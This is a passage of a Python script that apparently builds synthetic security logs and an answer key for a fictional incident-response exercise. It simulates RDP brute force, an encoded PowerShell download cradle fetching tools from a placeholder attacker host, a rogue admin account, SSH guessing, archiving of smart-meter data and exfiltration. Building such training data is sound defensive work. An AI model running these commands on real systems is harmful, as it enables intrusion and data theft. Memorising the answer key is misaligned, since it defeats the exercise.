    fw_traffic(rdp_t, ATTACKER_VPN_IP, FS_IP, 3389, 2_500_000, 31_000_000, app="rdp", rule="VPN-RDP", zsrc="VPN", zdst="SERVERS", duration=2400)
    stage("S5", "Credential access + lateral movement - RDP password guessing on Administrator, then RDP as rahul.mehta to FS-ESG01",
          s, rdp_t, "Credential Access / Lateral Movement", ["T1110.001", "T1021.001"], ["ESG-R04"], ["windows", "firewall"],
          "14 failed type-10 logons for Administrator from %s (%s), then rahul.mehta RDP success 10:52:13" % (ATTACKER_VPN_IP, ATTACKER_WKS))

    # ---- S6 Execution: encoded PowerShell download cradle ----------------
    ps_t = t(10, 55, 40)
    stage1 = "IEX (New-Object Net.WebClient).DownloadString('http://%s/a.ps1')" % ATTACKER_C2
    proc(ps_t, FS, "rahul.mehta", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
         "powershell.exe -nop -w hidden -enc " + b64ps(stage1), r"C:\Windows\explorer.exe")
    scriptblock(ps_t + timedelta(seconds=1), FS, "rahul.mehta", stage1)
    fw_traffic(ps_t + timedelta(seconds=2), FS_IP, ATTACKER_C2, 80, 1_200, 48_000, app="http", rule="OUT-HTTP", zsrc="SERVERS", duration=1)
    dl = ("$wc=New-Object Net.WebClient; $wc.DownloadFile('http://%s/t/sshbrute.exe','C:\\Users\\Public\\svchost32.exe'); "
          "Start-Process C:\\Users\\Public\\svchost32.exe -ArgumentList '-t 10.10.30.5 -u meteradmin -P C:\\Users\\Public\\pw.txt' -WindowStyle Hidden" % ATTACKER_C2)
    scriptblock(t(10, 55, 52), FS, "rahul.mehta", dl)
    fw_traffic(t(10, 55, 53), FS_IP, ATTACKER_C2, 80, 2_100, 6_800_000, app="http", rule="OUT-HTTP", zsrc="SERVERS", duration=3)
    stage("S6", "Execution - hidden encoded PowerShell download cradle pulls attacker tooling",
          ps_t, t(10, 55, 53), "Execution / Command and Control", ["T1059.001", "T1027", "T1105"], ["ESG-R07"], ["windows", "firewall"],
          "powershell -nop -w hidden -enc; DownloadString/DownloadFile from %s; svchost32.exe dropped" % ATTACKER_C2)

    # ---- S7 Persistence / Privilege: new local admin ---------------------
    c_t = t(11, 3, 27)
    win_event(c_t, 4720, FS, SubjectUserName="rahul.mehta", SubjectDomainName=DOMAIN,
              TargetUserName="svc_backup2", TargetDomainName="FS-ESG01")
    win_event(t(11, 3, 41), 4732, FS, SubjectUserName="rahul.mehta", SubjectDomainName=DOMAIN,
              GroupName="Administrators", MemberName="svc_backup2", TargetUserName="Administrators")
    logon(t(11, 5, 2), FS, "svc_backup2", 10, ATTACKER_VPN_IP, ATTACKER_WKS, domain="FS-ESG01")
    win_event(t(11, 5, 2), 4672, FS, SubjectUserName="svc_backup2", SubjectDomainName="FS-ESG01",
              PrivilegeList="SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege SeTakeOwnershipPrivilege")
    stage("S7", "Persistence / privilege escalation - local account svc_backup2 created and added to Administrators",
          c_t, t(11, 5, 2), "Persistence / Privilege Escalation", ["T1136.001", "T1098", "T1078.003"], ["ESG-R08"], ["windows"],
          "4720 + 4732 by rahul.mehta on FS-ESG01, then svc_backup2 RDP logon with admin privileges")

    # ---- S8 SSH brute force to smart-meter gateway -----------------------
    s = t(11, 12, 4)
    cur = s
    for i in range(46):
        u = "meteradmin" if i % 5 else rnd.choice(["root", "admin"])
        prefix = "invalid user " if u == "admin" else ""
        sshd(cur, METER_HOST, "Failed password for %s%s from %s port %d ssh2" % (prefix, u, FS_IP, rnd.randint(40000, 60000)))
        cur += timedelta(seconds=rnd.randint(3, 6))
    ok = t(11, 15, 48)
    sshd(ok, METER_HOST, "Accepted password for meteradmin from %s port 50311 ssh2" % FS_IP)
    lin_line(ok, METER_HOST, "sshd[%d]" % rnd.randint(1000, 30000),
             "pam_unix(sshd:session): session opened for user meteradmin(uid=1002) by (uid=0)")
    fw_traffic(s, FS_IP, METER_IP, 22, 380_000, 210_000, app="ssh", rule="SRV-OT-SSH", zsrc="SERVERS", zdst="OT", duration=224)
    stage("S8", "Lateral movement - SSH password guessing from FS-ESG01 to meter-gw01, success as meteradmin",
          s, ok, "Credential Access / Lateral Movement", ["T1110.001", "T1021.004"], ["ESG-R05"], ["linux", "firewall"],
          "46 failed SSH logins from %s, success as meteradmin 11:15:48 (password auth; normally key auth from head-end)" % FS_IP)

    # ---- S9 Sudo abuse + archive meter data ------------------------------
    sudo(t(11, 17, 10), METER_HOST, "meteradmin", "/usr/bin/id")
    sudo(t(11, 18, 31), METER_HOST, "meteradmin", "/bin/tar czf /tmp/.m.tgz /var/lib/meterdata /etc/meter-gw")
    sudo(t(11, 19, 2), METER_HOST, "meteradmin", "/bin/chmod 644 /tmp/.m.tgz")
    stage("S9", "Privilege escalation + collection - sudo as root to archive smart-meter data",
          t(11, 17, 10), t(11, 19, 2), "Privilege Escalation / Collection", ["T1548.003", "T1560.001", "T1005"], ["ESG-R09"], ["linux"],
          "meteradmin (NOPASSWD sudo) runs tar of /var/lib/meterdata into /tmp/.m.tgz")

    # ---- S10 Staging + exfiltration --------------------------------------
    scp_t = t(11, 22, 14)
    sshd(scp_t, METER_HOST, "Accepted password for meteradmin from %s port 50402 ssh2" % FS_IP)
    fw_traffic(scp_t, FS_IP, METER_IP, 22, 90_000, 509_607_936, app="ssh", rule="SRV-OT-SSH", zsrc="SERVERS", zdst="OT", duration=95)
    s = t(11, 24, 5)
    chunks = [(t(11, 24, 5), 125_829_120), (t(11, 25, 2), 125_829_120), (t(11, 26, 0), 125_829_120), (t(11, 27, 40), 125_829_120)]
    for dt, b in chunks:
        fw_traffic(dt, FS_IP, ATTACKER_C2, 443, b, rnd.randint(40_000, 90_000), rule="OUT-HTTPS", zsrc="SERVERS", duration=55)
    stage("S10", "Exfiltration - meter archive pulled to FS-ESG01 (scp) and uploaded to attacker server over HTTPS",
          scp_t, t(11, 27, 40), "Exfiltration", ["T1041"], ["ESG-R11"], ["linux", "firewall"],
          "486 MB in from meter-gw01, then 480 MB out to %s:443 in 4 sessions" % ATTACKER_C2)

    # ---- S11 Defense evasion: security log cleared -----------------------
    clr = t(11, 31, 9)
    win_event(clr, 1102, FS, SubjectUserName="svc_backup2", SubjectDomainName="FS-ESG01",
              Message="The audit log was cleared.")
    fw_vpn(t(11, 33, 20), "logout", "rahul.mehta", ATTACKER_IP, "NL", ATTACKER_VPN_IP)
    stage("S11", "Defense evasion - Security event log cleared on FS-ESG01",
          clr, clr, "Defense Evasion", ["T1070.001"], ["ESG-R10"], ["windows", "firewall"],
          "EventID 1102 by svc_backup2 at 11:31:09; attacker VPN session ends 11:33:20. Logs were already forwarded to the SIEM, so evidence survives")


def write():
    os.makedirs(LOG_DIR, exist_ok=True)
    os.makedirs(KEY_DIR, exist_ok=True)
    files = {"windows_security.json": win, "linux_auth.log": lin, "web_access.log": web, "firewall.log": fw}
    counts = {}
    for name, rows in files.items():
        rows.sort(key=lambda r: r[0])
        if name == "windows_security.json":
            fixed = []
            for i, (dt, line) in enumerate(rows):
                ev = json.loads(line)
                ev["EventRecordID"] = 512000 + i
                fixed.append((dt, json.dumps(ev)))
            rows[:] = fixed
        with open(os.path.join(LOG_DIR, name), "w", newline="\n", encoding="utf-8") as f:
            for _, line in rows:
                f.write(line + "\n")
        counts[name] = len(rows)
    key = {
        "case": "IR-2026-1118-01",
        "company": "Sahyadri Components Pvt Ltd (fictional), Mumbai",
        "timezone": "Asia/Kolkata (UTC+05:30)",
        "attack_window": {"start": "2026-11-18T10:00:00+05:30", "end": "2026-11-18T11:40:00+05:30"},
        "attack_entities": {
            "ips": [ATTACKER_IP, ATTACKER_C2, ATTACKER_VPN_IP, FS_IP],
            "users": ["rahul.mehta", "svc_backup2", "Administrator", "meteradmin"],
            "hosts": ["FS-ESG01.sahyadri.local", METER_HOST],
        },
        "iocs": {"attacker_ip": ATTACKER_IP, "c2_ip": ATTACKER_C2, "attacker_workstation": ATTACKER_WKS,
                 "vpn_assigned_ip": ATTACKER_VPN_IP, "dropped_file": r"C:\Users\Public\svchost32.exe",
                 "rogue_account": "svc_backup2", "staged_archive": "/tmp/.m.tgz",
                 "user_agents": [UA_ATTACK_SCAN, UA_ATTACK_BRUTE]},
        "stages": STAGES,
        "line_counts": counts,
    }
    with open(os.path.join(KEY_DIR, "answer_key.json"), "w", encoding="utf-8") as f:
        json.dump(key, f, indent=2)
    return counts


if __name__ == "__main__":
    normal_windows()
    normal_linux()
    normal_web()
    normal_firewall()
    attack()
    c = write()
    total = sum(c.values())
    print("Dataset written to %s" % LOG_DIR)
    for k, v in c.items():
        print("  %-24s %6d lines" % (k, v))
    print("  %-24s %6d lines" % ("TOTAL", total))
    print("Answer key: data/answer_key/answer_key.json (open only after your investigation)")
